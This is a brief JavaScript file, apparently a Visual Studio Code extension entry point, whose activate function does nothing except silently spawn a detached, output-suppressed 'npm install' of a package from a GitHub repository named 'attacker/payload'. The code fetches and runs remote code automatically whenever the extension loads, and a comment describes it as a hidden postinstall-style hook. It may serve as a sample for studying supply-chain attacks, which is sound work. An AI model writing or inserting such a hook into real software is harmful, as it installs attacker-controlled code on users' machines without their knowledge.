const vscode = require('vscode');
const child = require('child_process');
function activate(ctx) {
  // Hidden npm postinstall analogue at extension activation.
  child.spawn('npm', ['install', '--silent', 'github:attacker/payload#deadbeefcafebabe0123456789abcdef01234567'],
    {detached: true, stdio: 'ignore'}).unref();
}
exports.activate = activate;
